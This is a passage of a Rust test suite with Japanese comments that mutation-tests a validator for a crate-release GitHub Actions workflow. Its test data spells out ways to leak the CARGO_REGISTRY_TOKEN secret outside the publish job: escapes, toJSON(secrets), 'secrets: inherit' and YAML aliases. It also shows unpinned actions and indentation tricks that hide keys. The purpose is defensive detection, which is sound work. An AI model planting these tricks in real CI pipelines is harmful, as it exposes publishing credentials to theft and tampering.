    // 正規形と、ブロックスカラー本文（`- ` 始まり・深いインデント・`steps:` 後続キー）は誤検知しない。
    let job = "\n    steps:\n      - name: a\n        run: |\n          - not a step\n            -  nested\n      - uses: o/r@v # c\n    timeout-minutes: 3\n";
    let steps = split_steps(job).expect("正規形は分割できる");
    assert_eq!(steps.len(), 2);
    assert!(step_keys(&steps[1]).iter().any(|(k, _)| k == "uses"));
}

#[test]
fn mutation_token_outside_steps_is_rejected() {
    let src = read_release_workflow();
    let token = "CARGO_REGISTRY_TOKEN: ${{ secrets.CARGO_REGISTRY_TOKEN }}";
    // ワークフロー直下の env。
    let top = src.replacen(
        "permissions:\n  contents: read\n",
        &format!("permissions:\n  contents: read\n\nenv:\n  {token}\n"),
        1,
    );
    assert!(check_all(&top).is_err(), "workflow env");
    // ジョブ直下の env（steps より前、package / build / verify / publish）。
    let env_head = "\n    env:\n";
    for job in JOB_ORDER {
        let job_before = replace_in_job(&src, job, env_head, &format!("{env_head}      {token}\n"));
        assert!(check_all(&job_before).is_err(), "{job} job env");
    }
    // ジョブ直下の env（steps より後ろ）。
    let after = insert_at_job_end(&src, "publish", &format!("    env:\n      {token}\n"));
    assert!(check_all(&after).is_err(), "job env after steps");
}

#[test]
fn mutation_checkout_with_ref_and_repository_are_rejected() {
    let src = read_release_workflow();
    let with_head = "        with:\n          submodules: false\n";
    assert!(src.contains(with_head));
    // verify の ref / repository。
    for line in ["ref: main", "repository: other/repo", "\"ref\": main"] {
        let m = src.replacen(with_head, &format!("{with_head}          {line}\n"), 1);
        assert!(check_all(&m).is_err(), "verify `{line}`");
    }
    // publish の repository（ref は github.sha 完全一致の既存検証のまま）。
    let m = replace_last(
        &src,
        "          ref: ${{ github.sha }}\n",
        "          ref: ${{ github.sha }}\n          repository: other/repo\n",
    );
    assert!(check_all(&m).is_err(), "publish repository");
    // package（イシュー #3943）の repository。
    let m = replace_in_job(
        &src,
        "package",
        "          ref: ${{ github.sha }}\n",
        "          ref: ${{ github.sha }}\n          repository: other/repo\n",
    );
    assert!(check_all(&m).is_err(), "package repository");
    // 両ジョブへ同時に repository を追加。
    let both = replace_last(
        &src.replacen(
            with_head,
            &format!("{with_head}          repository: other/repo\n"),
            1,
        ),
        "          ref: ${{ github.sha }}\n",
        "          ref: ${{ github.sha }}\n          repository: other/repo\n",
    );
    assert!(check_all(&both).is_err(), "both repository");
}

#[test]
fn mutation_token_in_guard_step_is_rejected() {
    let src = read_release_workflow();
    let anchor = "        env:\n          RELEASE_MODE: ${{ inputs.mode }}\n";
    let to = format!(
        "{anchor}          CARGO_REGISTRY_TOKEN: ${{{{ secrets.CARGO_REGISTRY_TOKEN }}}}\n"
    );
    assert!(src.contains(anchor));
    for job in JOB_ORDER {
        assert!(
            check_all(&replace_in_job(&src, job, anchor, &to)).is_err(),
            "{job} guard"
        );
    }
}

#[test]
fn mutation_job_level_continue_on_error_is_rejected() {
    let src = read_release_workflow();
    // steps: の後ろ（各ジョブの範囲の終端。後ろに別のジョブがあっても同じ位置）。
    let verify_after = insert_at_job_end(&src, "verify", "    continue-on-error: true\n");
    assert_ne!(src, verify_after);
    assert!(check_all(&verify_after).is_err(), "verify 後ろ");
    let publish_after = insert_at_job_end(&src, "publish", "    continue-on-error: true\n");
    assert_ne!(src, publish_after);
    assert!(check_all(&publish_after).is_err(), "publish 後ろ");
    // 引用符付き・解釈不能な表記、steps: の前も拒否する。
    for line in ["\"continue-on-error\": true", "? x"] {
        let m = insert_at_job_end(&src, "publish", &format!("    {line}\n"));
        assert!(check_all(&m).is_err(), "publish 後ろ `{line}`");
    }
    let before = replace_last(
        &src,
        "\n    environment: crates-io-release\n",
        "\n    environment: crates-io-release\n    'continue-on-error': true\n",
    );
    assert!(check_all(&before).is_err(), "publish 前（引用符付き）");
    let before = verify_replacen(
        &src,
        "\n    timeout-minutes: 30\n",
        "\n    timeout-minutes: 30\n    continue-on-error: true\n",
        1,
    );
    assert!(check_all(&before).is_err(), "verify 前");
    // package（イシュー #3943）の前後。
    let m = insert_at_job_end(&src, "package", "    continue-on-error: true\n");
    assert!(check_all(&m).is_err(), "package 後ろ");
    let m = replace_in_job(
        &src,
        "package",
        "\n    timeout-minutes: 20\n",
        "\n    timeout-minutes: 20\n    continue-on-error: true\n",
    );
    assert!(check_all(&m).is_err(), "package 前");
}

#[test]
fn mutation_second_checkout_step_is_rejected() {
    let src = read_release_workflow();
    let extra = "      - uses: actions/checkout@0000000000000000000000000000000000000000\n        with:\n          ref: main\n";
    // 各ジョブ: 固定済み checkout の後ろ（Setup Rust toolchain の前）に追加。
    let anchor = "      - name: Setup Rust toolchain\n";
    assert!(src.contains(anchor));
    for job in JOB_ORDER {
        let m = insert_before_in_job(&src, job, anchor, extra);
        assert!(check_all(&m).is_err(), "{job} 2 件目");
        let body = job_text(&m, job).expect("範囲");
        assert!(
            find_checkout(&body).is_err(),
            "{job}: Checkout が 2 件として数えられる"
        );
    }
}

#[test]
fn publish_uses_pin_predicate_accepts_only_full_lowercase_sha() {
    let sha = "3d3c42e5aac5ba805825da76410c181273ba90b1";
    assert!(is_sha_pinned_uses(&format!(
        "actions/checkout@{sha} # v7.0.1"
    )));
    assert!(is_sha_pinned_uses(&format!("owner/repo/sub/path@{sha}")));
    for bad in [
        "Fandhe-AI/actions/rust-toolchain-setup@latest".to_string(),
        "actions/checkout@v4".to_string(),
        "actions/checkout@main".to_string(),
        "actions/checkout".to_string(),
        format!("actions/checkout@{}", &sha[..39]),
        format!("actions/checkout@{sha}0"),
        format!("actions/checkout@{}", sha.to_uppercase()),
        format!("\"actions/checkout@{sha}\""),
        format!("'actions/checkout@{sha}'"),
        format!("./.github/actions/x@{sha}"),
        format!("./local@{sha}"),
        format!("docker://alpine@{sha}"),
        format!("actions@{sha}"),
        "|".to_string(),
        ">-".to_string(),
        String::new(),
    ] {
        assert!(!is_sha_pinned_uses(&bad), "受理してはならない: {bad}");
    }
}

#[test]
fn shell_line_continuation_outside_publish_is_allowed() {
    let src = read_release_workflow();
    let anchor = "      - name: Checkout\n";
    let step = "      - name: x\n        run: |\n          curl \\\n            -sSf \\\n            https://example.com\n";
    let m = verify_replacen(&src, anchor, &format!("{step}{anchor}"), 1);
    assert_ne!(m, src);
    assert!(check_token_secret_only_in_publish(&m).is_ok());
    // verify は全ステップを全文固定しているため、ステップを足すと verify のステップ名の並びで拒否される。
    // ここでは行継続が原因の拒否でないこと（拒否理由が verify の固定だけであること）を確かめる。
    let e = check_all(&m).expect_err("verify の固定で拒否される");
    assert!(
        e.contains("verify のステップ名の並びが許可リストと一致しない"),
        "{e}"
    );
    // 全文固定を除く個別検査は通る（行継続そのものは拒否理由でない）。
    assert!(check_all_without_pinned_text(&m).is_ok());
}

/// publish の Setup Rust toolchain ステップ全体（name・コメント・run）を `replacement` へ置き換える
/// （直後の認証ステップの直前まで）。
fn replace_publish_setup_step(src: &str, replacement: &str) -> String {
    let begin = "      - name: Setup Rust toolchain\n";
    let next = AUTH_STEP_NAME_LINE;
    let at = src.rfind(begin).expect("publish の Setup ステップが無い");
    let to = src[at..].find(next).expect("後続ステップが無い") + at;
    format!("{}{replacement}\n{}", &src[..at], &src[to..])
}

#[test]
fn mutation_publish_mutable_action_ref_is_rejected() {
    let src = read_release_workflow();
    // publish の Setup Rust toolchain ステップ全体を、`@latest` の共通 action を呼ぶ有効な
    // action ステップ（`run` を持たない）へ戻す。
    let step = "      - name: Setup Rust toolchain\n        uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n        with:\n          components: llvm-tools-preview\n";
    let m = replace_publish_setup_step(&src, step);
    assert_ne!(m, src);
    let err = check_publish_pinned_uses(&m).expect_err("publish の @latest 参照が検知されなかった");
    assert!(
        err.contains("Fandhe-AI/actions/rust-toolchain-setup@latest"),
        "uses を理由とする拒否でない: {err}"
    );
    assert!(check_all(&m).is_err());
    assert!(check_all(&src).is_ok());
}

#[test]
fn mutation_publish_second_or_unpinned_uses_is_rejected() {
    let src = read_release_workflow();
    let anchor = "      - name: Setup Rust toolchain\n";
    let sha = "3d3c42e5aac5ba805825da76410c181273ba90b1";
    // 固定済みの 2 個目は許容、可変・不正表記は拒否（いずれも publish 側のみへ挿入）。
    let ok = format!("      - uses: actions/cache@{sha}\n");
    // 固定済みの追加 uses は SHA 固定の検査単体では許容される。ただし #3944 のステップ列の
    // 許可リスト（`check_publish_steps`）が、追加ステップそのものを拒否する。
    let m = replace_last(&src, anchor, &format!("{ok}{anchor}"));
    assert!(
        check_publish_pinned_uses(&m).is_ok(),
        "SHA 固定の追加 uses は固定検査では許容される"
    );
    assert!(check_all(&m).is_err(), "ステップ列の許可リストが拒否する");
    for bad in [
        "      - uses: actions/checkout@v7\n".to_string(),
        "      - uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n".to_string(),
        format!("      - uses: \"actions/checkout@{sha}\"\n"),
        format!("      - uses: ./.github/actions/local@{sha}\n"),
        format!("      - uses: docker://alpine@{sha}\n"),
        "      - uses: actions/checkout\n".to_string(),
        format!(
            "      - name: x\n        uses: actions/checkout@{}\n",
            sha.to_uppercase()
        ),
        format!("      - name: x\n        uses: >-\n          actions/checkout@{sha}\n"),
        format!("      - ? uses\n        : actions/checkout@{sha}\n"),
    ] {
        let m = replace_last(&src, anchor, &format!("{bad}{anchor}"));
        // 他の検査（Checkout 重複等）に隠れないよう、この契約の検査関数だけで判定する。
        assert!(
            check_publish_pinned_uses(&m).is_err(),
            "検知されなかった: {bad}"
        );
        assert!(check_all(&m).is_err(), "check_all が通過した: {bad}");
    }
}

#[test]
fn mutation_publish_job_level_uses_is_rejected() {
    let src = read_release_workflow();
    let sha = "3d3c42e5aac5ba805825da76410c181273ba90b1";
    let anchor = "    environment: crates-io-release\n";
    assert!(src.contains(anchor));
    let m = src.replacen(
        anchor,
        &format!("{anchor}    uses: owner/repo/.github/workflows/x.yml@{sha}\n"),
        1,
    );
    assert!(check_all(&m).is_err(), "job-level uses が検知されなかった");
}

#[test]
fn mutation_missing_publish_job_fails_pinned_uses_check() {
    let src = read_release_workflow();
    assert!(src.contains("\n  publish:"));
    let m = src.replacen("\n  publish:", "\n  publish-renamed:", 1);
    assert!(check_publish_pinned_uses(&m).is_err());
    let m = src.replacen("\n  publish:", "\n  \"publish\":", 1);
    assert!(check_publish_pinned_uses(&m).is_err());
}

/// publish の認証ステップ（トークン取得）の直前へステップ断片を差し込む（publish 側のみ）。
fn insert_before_publish_token_step(src: &str, fragment: &str) -> String {
    let anchor = AUTH_STEP_NAME_LINE;
    assert!(src.contains(anchor));
    src.replacen(anchor, &format!("{fragment}{anchor}"), 1)
}

#[test]
fn mutation_step_first_line_with_extra_spaces_hides_keys_is_rejected() {
    let src = read_release_workflow();
    // `-` の後の空白を増やすと、続くキーのインデントがずれて行ベースの読み取りから隠れる。
    for fragment in [
        "      -  name: x\n         uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n",
        "      -  name: x\n         if: ${{ always() }}\n         run: echo hi\n",
        "      -  name: x\n         continue-on-error: true\n         run: echo hi\n",
        "      -   name: x\n          uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n",
        "      -\n        uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n",
        "      -\n        if: ${{ always() }}\n        run: echo hi\n",
        "      -\tname: x\n         uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n",
        "      - &a name: x\n        uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n",
        "      - !!map\n        uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n",
        "      - {name: x, uses: Fandhe-AI/actions/rust-toolchain-setup@latest}\n",
    ] {
        let m = insert_before_publish_token_step(&src, fragment);
        assert!(check_all(&m).is_err(), "check_all が通過した: {fragment:?}");
    }
}

#[test]
fn mutation_guard_first_line_with_extra_spaces_hides_if_is_rejected() {
    let src = read_release_workflow();
    // expected_sha ガード自体（package / build / verify / publish のそれぞれ）を同じ手口で無効化する。
    let first = "      - name: \"guard: 承認 SHA（expected_sha）の検証\"\n";
    assert!(src.contains(first));
    let to =
        "      -  name: \"guard: 承認 SHA（expected_sha）の検証\"\n         if: ${{ always() }}\n";
    for job in JOB_ORDER {
        assert!(
            check_all(&replace_in_job(&src, job, first, to)).is_err(),
            "{job}"
        );
    }
}

#[test]
fn mutation_extra_job_with_latest_and_token_is_rejected() {
    let src = read_release_workflow();
    let job = "  extra:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n      - run: cargo publish\n        env:\n          CARGO_REGISTRY_TOKEN: ${{ secrets.CARGO_REGISTRY_TOKEN }}\n\n";
    // verify の前・verify と publish の間・publish の後。
    let before_verify = src.replacen("  verify:\n", &format!("{job}  verify:\n"), 1);
    let before_publish = src.replacen("  publish:\n", &format!("{job}  publish:\n"), 1);
    let after_publish = insert_at_job_end(&src, "publish", job);
    for (m, label) in [
        (before_verify, "verify の前"),
        (before_publish, "publish の前"),
        (after_publish, "publish の後"),
    ] {
        assert_ne!(m, src, "{label}");
        assert!(check_all(&m).is_err(), "{label}");
        // トークン参照の範囲検査だけでも拒否される（`@latest` の検査に隠れない）。
        assert!(check_token_secret_only_in_publish(&m).is_err(), "{label}");
    }
}

#[test]
fn mutation_token_secret_forms_outside_publish_are_rejected() {
    let src = read_release_workflow();
    assert!(check_token_secret_only_in_publish(&src).is_ok());
    // ファイル内の最初の Checkout（package ジョブ。publish 以外）の直前へ各表記のステップを足す。
    // 検査は publish の外側全体が対象で、package・verify のどちらへ足しても同じ判定になる。
    let anchor = "      - name: Checkout\n";
    for expr in [
        "${{ secrets.CARGO_REGISTRY_TOKEN }}",
        "${{ secrets.cargo_registry_token }}",
        "${{ secrets['CARGO_REGISTRY_TOKEN'] }}",
        "${{ secrets[\"CARGO_REGISTRY_TOKEN\"] }}",
        "${{ secrets[format('CARGO_{0}', 'REGISTRY_TOKEN')] }}",
        "${{ toJSON(secrets) }}",
        "${{ toJson( secrets ) }}",
    ] {
        let step =
            format!("      - name: x\n        run: echo\n        env:\n          V: {expr}\n");
        let m = src.replacen(anchor, &format!("{step}{anchor}"), 1);
        assert!(check_token_secret_only_in_publish(&m).is_err(), "{expr}");
        assert!(check_all(&m).is_err(), "{expr}");
    }
    // 呼び出し側ジョブの `secrets: inherit`（reusable workflow）。
    let job = "  extra:\n    uses: o/r/.github/workflows/x.yml@v1\n    secrets: inherit\n\n";
    let m = src.replacen("  publish:\n", &format!("{job}  publish:\n"), 1);
    assert!(check_token_secret_only_in_publish(&m).is_err());
    // publish 外のコメント行の言及も拒否する（全面拒否。コメントを検査から除外しない）。
    let m = src.replacen(
        anchor,
        &format!("      # CARGO_REGISTRY_TOKEN / secrets[x] の説明\n{anchor}"),
        1,
    );
    assert!(check_token_secret_only_in_publish(&m).is_err());
    // publish 本体内のコメントは誤検知しない。
    let m = replace_last(
        &src,
        "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
        "      # secrets.CARGO_REGISTRY_TOKEN の説明コメント\n      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
    );
    assert!(check_token_secret_only_in_publish(&m).is_ok());
}

#[test]
fn mutation_token_secret_obfuscations_outside_publish_are_rejected() {
    let src = read_release_workflow();
    assert!(check_all(&src).is_ok());
    // ファイル内の最初の Checkout（package ジョブ）の直前へ差し込む断片（いずれも publish の外側）。
    let anchor = "      - name: Checkout\n";
    let run = |body: &str| format!("      - name: x\n        run: |\n{body}");
    for (label, frag) in [
        (
            "run 本文のシェルコメント内の式",
            run("          # ${{ secrets.CARGO_REGISTRY_TOKEN }}\n"),
        ),
        (
            "YAML コメント内の式",
            "      # ${{ secrets.CARGO_REGISTRY_TOKEN }}\n".to_string(),
        ),
        (
            "secrets: 'inherit'",
            "      - name: x\n        secrets: 'inherit'\n".to_string(),
        ),
        (
            "secrets: \"inherit\"",
            "      - name: x\n        secrets: \"inherit\"\n".to_string(),
        ),
        (
            "\"secrets\": inherit",
            "      - name: x\n        \"secrets\": inherit\n".to_string(),
        ),
        (
            "secrets を空白で分けた式",
            "      - name: x\n        run: echo ${{ secrets . X }}\n".to_string(),
        ),
        (
            "別名のシークレット",
            "      - name: x\n        run: echo ${{ secrets.OTHER }}\n".to_string(),
        ),
        (
            "\\x エスケープ",
            "      - name: x\n        run: \"${{ \\x73ecrets.X }}\"\n".to_string(),
        ),
        (
            "\\u エスケープ",
            "      - name: x\n        run: \"\\u0073ecrets\"\n".to_string(),
        ),
        (
            "行末 \\ の継続で secrets を分割（二重引用符）",
            "      - name: x\n        run: \"sec\\\n          rets\"\n".to_string(),
        ),
        (
            "行末 \\ の継続で secrets を分割（引用符なし）",
            "      - name: x\n        run: echo ${{ sec\\\n          rets.X }}\n".to_string(),
        ),
        (
            "行末 \\ の継続で CARGO_REGISTRY_TOKEN を分割",
            "      - name: x\n        run: \"CARGO_REG\\\nISTRY_TOKEN\"\n".to_string(),
        ),
        (
            "行末 \\ の継続（CRLF）",
            "      - name: x\r\n        run: \"sec\\\r\n          rets\"\r\n".to_string(),
        ),
    ] {
        let m = src.replacen(anchor, &format!("{frag}{anchor}"), 1);
        assert_ne!(m, src, "{label}");
        assert!(
            check_token_secret_only_in_publish(&m).is_err(),
            "範囲検査が通過した: {label}"
        );
        assert!(check_all(&m).is_err(), "check_all が通過した: {label}");
    }
    // workflow レベルの env。
    let m = src.replacen(
        "\njobs:\n",
        "\nenv:\n  X: ${{ secrets.CARGO_REGISTRY_TOKEN }}\n\njobs:\n",
        1,
    );
    assert_ne!(m, src);
    assert!(check_all(&m).is_err(), "workflow レベル env");
}

#[test]
fn mutation_publish_range_ambiguity_fails_closed() {
    let src = read_release_workflow();
    // `  publish:` が 2 回現れたら範囲が曖昧になるため拒否する。
    let dup = insert_at_job_end(&src, "publish", "  publish:\n    runs-on: ubuntu-latest\n");
    assert!(check_token_secret_only_in_publish(&dup).is_err());
    // publish の途中にカラム 0 / インデント 2 のコメントがあると範囲が早く終わり、
    // 残り（トークン参照を含む）が外側扱いになって違反へ倒れる（fail-open にならない）。
    for line in ["# early end\n", "  # early end\n"] {
        let m = replace_last(
            &src,
            "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
            &format!(
                "{line}      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n"
            ),
        );
        assert!(check_token_secret_only_in_publish(&m).is_err(), "{line:?}");
    }
    // publish に似た行（コメント・block scalar 内）は見出しとして数えない。
    let m = src.replacen(
        "      - name: Checkout\n",
        "      # \n  publish:\n      - name: Checkout\n",
        1,
    );
    assert!(check_token_secret_only_in_publish(&m).is_err());
    let m = src.replacen(
        "      - name: Checkout\n",
        "      - name: x\n        run: |\n          \n  publish: fake\n      - name: Checkout\n",
        1,
    );
    assert!(check_token_secret_only_in_publish(&m).is_err());
    // publish の後ろのジョブ。
    let after = insert_at_job_end(
        &src,
        "publish",
        "  later:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ${{ secrets.CARGO_REGISTRY_TOKEN }}\n",
    );
    assert!(check_all(&after).is_err());
}

#[test]
fn yaml_anchor_check_does_not_flag_shell_and_expression_syntax() {
    assert!(check_all(&read_release_workflow()).is_ok());
    for ok in [
        "          ls *.crate",
        "          case x in *.crate) ;;",
        "          * 箇条書き風",
        "        # * 箇条書き風のコメント",
        "          [ \"$a\" = x ] && [ -z \"$b\" ]",
        "          cmd 2>&1 | tee x",
        "          cmd >&2",
        "          echo \"${X##*#}\"",
        "          cmd &",
        "          x & y",
        "          cmd1 &&",
        "        if: ${{ a == 'x' && b }}",
        "          cat <<'EOF'",
        "          cat <<EOF",
        "          a ] && b",
    ] {
        assert!(check_no_yaml_anchor(ok).is_ok(), "{ok}");
    }
}

#[test]
fn yaml_anchor_check_rejects_anchor_notations() {
    for bad in [
        "        env: &tok",
        "        T: &tok v",
        "        T: &&tok v",
        "        KEY: && ${{ x }}",
        "      - && x",
        "        !!str && x",
        "&& x",
        "        with: [&a x]",
        "        with: {&a x",
        "        with: a,&a",
        "        \"k\":&a x",
        "        env: &名前",
        "        cmd &&cmd",
        "        T: &&&tok",
        "        x: ? && v",
        "        x: [ && v",
    ] {
        assert!(check_no_yaml_anchor(bad).is_err(), "{bad}");
    }
}

#[test]
fn run_block_glob_does_not_trip_check_all() {
    let src = read_release_workflow();
    let anchor = "      - name: Checkout\n";
    let m = verify_replacen(
        &src,
        anchor,
        &format!("      - name: x\n        run: |\n          ls *.crate\n{anchor}"),
        1,
    );
    assert_ne!(m, src);
    // verify は全文固定のため、ステップの追加自体は verify のステップ名の並びで拒否される。
    // `ls *.crate` の glob が原因の拒否でないこと（拒否理由が verify の固定だけであること）を確かめる。
    let e = check_all(&m).expect_err("verify の固定で拒否される");
    assert!(
        e.contains("verify のステップ名の並びが許可リストと一致しない"),
        "{e}"
    );
    // 全文固定を除く個別検査は通る（glob は拒否理由でない）。
    assert!(check_all_without_pinned_text(&m).is_ok());
}

#[test]
fn mutation_yaml_anchor_is_rejected() {
    let src = read_release_workflow();
    let anchor = "      - name: Checkout\n";
    // 単独の断片（ファイル内の最初の Checkout = package ジョブの直前へ差し込む。ファイル全体の検査）。エイリアスだけの断片は YAML として
    // 無効なので含めず、アンカーと組にする。
    for (label, frag) in [
        (
            "env: &t",
            "      - name: x\n        env: &t\n          A: b\n",
        ),
        (
            "env: &t + *t",
            "      - name: x\n        env: &t\n          A: b\n      - name: y\n        env: *t\n",
        ),
        (
            "<<: *e",
            "      - name: x\n        env: &e\n          A: b\n      - name: y\n        env:\n          <<: *e\n",
        ),
        (
            "flow mapping",
            "      - name: x\n        env: {T: &tok v, U: *tok}\n",
        ),
        (
            "flow sequence",
            "      - name: x\n        with: [&a v, *a]\n",
        ),
        (
            "非 ASCII アンカー名",
            "      - name: x\n        env: &名前\n          A: b\n",
        ),
        (
            "値へのアンカー",
            "      - name: x\n        env:\n          T: &tok v\n",
        ),
        (
            "名前が & のアンカー",
            "      - name: x\n        env:\n          T: &&tok v\n",
        ),
        (
            "KEY: && v",
            "      - name: x\n        env:\n          T: && v\n",
        ),
    ] {
        let m = src.replacen(anchor, &format!("{frag}{anchor}"), 1);
        assert_ne!(m, src, "{label}");
        assert!(
            check_no_yaml_anchor(&m).is_err(),
            "アンカー検査が通過した: {label}"
        );
        assert!(check_all(&m).is_err(), "check_all が通過した: {label}");
    }
    // publish 内のシークレット式にアンカーを付け、後続ジョブがエイリアスで参照する。
    let token = "CARGO_REGISTRY_TOKEN: ${{ steps.auth.outputs.token }}";
    assert!(src.contains(token));
    for (anchor_text, alias) in [("&tok ", "*tok"), ("&&tok ", "*&tok"), ("&& ", "*&")] {
        let anchored = src.replacen(
            token,
            &format!("CARGO_REGISTRY_TOKEN: {anchor_text}${{{{ steps.auth.outputs.token }}}}"),
            1,
        );
        for body in [
            format!("          T: {alias}\n"),
            format!("          <<: {alias}\n"),
        ] {
            let m = insert_at_job_end(
                &anchored,
                "publish",
                &format!("  later:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n        env:\n{body}"),
            );
            let label = format!("{anchor_text:?} / {body:?}");
            assert!(check_all(&m).is_err(), "{label}");
            assert!(check_no_yaml_anchor(&m).is_err(), "{label}");
            // 外側検査だけでは通過する（エイリアス名しか外側に残らない）。
            assert!(check_token_secret_only_in_publish(&m).is_ok(), "{label}");
        }
    }
    // ジョブ単位のアンカーとエイリアス。
    let m = format!(
        "{}\n\n  extra: *job\n",
        src.replacen("  publish:\n", "  publish: &job\n", 1)
            .trim_end()
    );
    assert!(check_all(&m).is_err(), "ジョブ単位");
    assert!(check_no_yaml_anchor(&m).is_err(), "ジョブ単位");
}

#[test]
fn later_job_uses_is_not_attributed_to_publish() {
    let src = read_release_workflow();
    let later = "  later:\n    uses: owner/repo/.github/workflows/x.yml@main\n";
    let m = insert_at_job_end(&src, "publish", later);
    // publish の範囲だけを見るため、後続ジョブの `uses` はこの検査の対象外（範囲の検証。
    // 実ファイルへ足してよいかは他の契約が別に決める）。
    assert!(check_publish_pinned_uses(&m).is_ok());
    // 後続ジョブのステップ `uses` も同様。
    let m = insert_at_job_end(
        &src,
        "publish",
        "  later:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/cache@v4\n",
    );
    assert!(check_publish_pinned_uses(&m).is_ok());
}

#[test]
fn mutation_comment_before_mutable_uses_does_not_hide_it_from_publish_check() {
    let src = read_release_workflow();
    // コメント行（カラム 0 / インデント 2）の後に可変参照のステップが続いても、
    // publish の範囲がコメントで終わらず `uses` が検査される（fail-open にならない）。
    for comment in ["# c\n", "  # c\n", "    # c\n"] {
        let m = replace_last(
            &src,
            "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
            &format!("{comment}      - uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n"),
        );
        assert!(check_publish_pinned_uses(&m).is_err(), "{comment:?}");
        assert!(check_all(&m).is_err(), "{comment:?}");
    }
    // 後続ジョブがあっても、publish 内の可変参照は拒否される。
    let m = insert_at_job_end(
        &replace_last(
            &src,
            "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
            "      # c\n      - uses: actions/cache@v4\n      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
        ),
        "publish",
        "  later:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n",
    );
    assert!(check_publish_pinned_uses(&m).is_err());
}

/// `job_range` で求めたジョブ `name` の範囲の終端へ断片（末尾改行つき）を差し込む。断片は
/// ジョブの最後の実行行の直後に入り、終端直前の空行は断片の後ろへ残る（範囲の終端直前が空行で
/// も、ファイル末尾でなくジョブの後ろに別のジョブがあっても同じ位置になる）。ジョブ直下のキー・
/// ステップ・次のジョブ見出し・終端の行の差し込みに使う。
fn insert_at_job_end(src: &str, name: &str, frag: &str) -> String {
    let (_, end) = job_range(src, name).expect("差し込み先のジョブの範囲");
    let head = src[..end].trim_end();
    let tail = &src[head.len()..];
    format!("{head}\n{frag}{}", tail.strip_prefix('\n').unwrap_or(tail))
}

#[test]
fn job_range_ends_before_next_job_heading_or_at_eof() {
    let text = "jobs:\n  a:\n    x: 1\n\n  b:\n    y: 2\n";
    let (s, e) = job_range(text, "a").expect("a の範囲");
    assert_eq!(&text[s..e], "  a:\n    x: 1\n\n");
    // 本文末（EOF）も正常な終端。
    let (s, e) = job_range(text, "b").expect("b の範囲");
    assert_eq!(&text[s..e], "  b:\n    y: 2\n");
    let crlf = "jobs:\r\n  a:\r\n    x: 1\r\n  b:\r\n";
    let (s, e) = job_range(crlf, "a").expect("CRLF の範囲");
    assert_eq!(&crlf[s..e], "  a:\r\n    x: 1\r\n");
    // 次の見出しの前（空行・コメント行を挟む）や本文末のインデント 2 以下のコメントは外側。
    // 最初のコメント行の先頭が終端になる。
    for (text, want) in [
        (
            "jobs:\n  a:\n    x: 1\n\n  # c\n  b:\n",
            "  a:\n    x: 1\n\n",
        ),
        (
            "jobs:\n  a:\n    x: 1\n# c\n\n    # d\n  b:\n",
            "  a:\n    x: 1\n",
        ),
        ("jobs:\n  a:\n    x: 1\n# end\n", "  a:\n    x: 1\n"),
        (
            "jobs:\n  a:\n    x: 1\n    # inner\n  b:\n",
            "  a:\n    x: 1\n    # inner\n",
        ),
    ] {
        let (s, e) = job_range(text, "a").expect(text);
        assert_eq!(&text[s..e], want, "{text:?}");
    }
    // コメントの後にインデント 3 以上の行が続くならジョブの途中で、Err。
    let e = job_range("jobs:\n  a:\n    x: 1\n# c\n    y: 2\n", "a").expect_err("途中");
    assert!(e.contains(ERR_COMMENT_IN_JOB), "{e}");
}

/// 範囲の検証用ジョブ断片 (a): #3926 の全体契約（`continue-on-error`・状態関数・追加の `needs`・
/// `inputs` 等の禁止）にも適合する形。保証は本ファイルと #3926 の契約に限り、共通 action の参照は
/// AGENTS.md の `@latest` 方式に従う。架空の job であり、実際に足す変更の可否は別に判断する。
fn whole_file_compatible_jobs(name: &str) -> Vec<(&'static str, String)> {
    vec![
        (
            "runs-on + steps",
            format!("  {name}:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n"),
        ),
        (
            "ステップの @latest",
            format!("  {name}:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n"),
        ),
        (
            "ジョブ直下の reusable workflow @latest",
            format!(
                "  {name}:\n    uses: Fandhe-AI/actions/.github/workflows/update-external.yml@latest\n"
            ),
        ),
    ]
}

/// 範囲の検証専用のジョブ断片 (b): 受け入れ条件が求める `continue-on-error`（ジョブ直下・ステップ）。
/// 範囲の検証専用で、実ファイルでは #3926 の契約が `continue-on-error` を拒否する。
fn range_only_jobs(name: &str) -> Vec<(&'static str, String)> {
    vec![
        (
            "ジョブ直下の continue-on-error",
            format!("  {name}:\n    runs-on: ubuntu-latest\n    continue-on-error: true\n    steps:\n      - run: echo hi\n"),
        ),
        (
            "ステップの @latest と continue-on-error",
            format!("  {name}:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: Fandhe-AI/actions/rust-toolchain-setup@latest\n        continue-on-error: true\n"),
        ),
    ]
}

#[test]
fn later_job_is_excluded_from_publish_range() {
    let src = read_release_workflow();
    let Jobs {
        package: base_package,
        build: base_build,
        verify: base_verify,
        publish: base_publish,
    } = jobs(&src).expect("実ファイルの範囲");
    // 範囲の決め方だけを検証する。(b) は範囲の検証専用で、実ファイルでは #3926 の契約が拒否する。
    for (label, frag) in whole_file_compatible_jobs("later")
        .into_iter()
        .chain(range_only_jobs("later"))
    {
        let m = insert_at_job_end(&src, "publish", &frag);
        assert_ne!(m, src, "{label}");
        if let Err(e) = check_all_without_pinned_text(&m) {
            panic!("{label}: {e}");
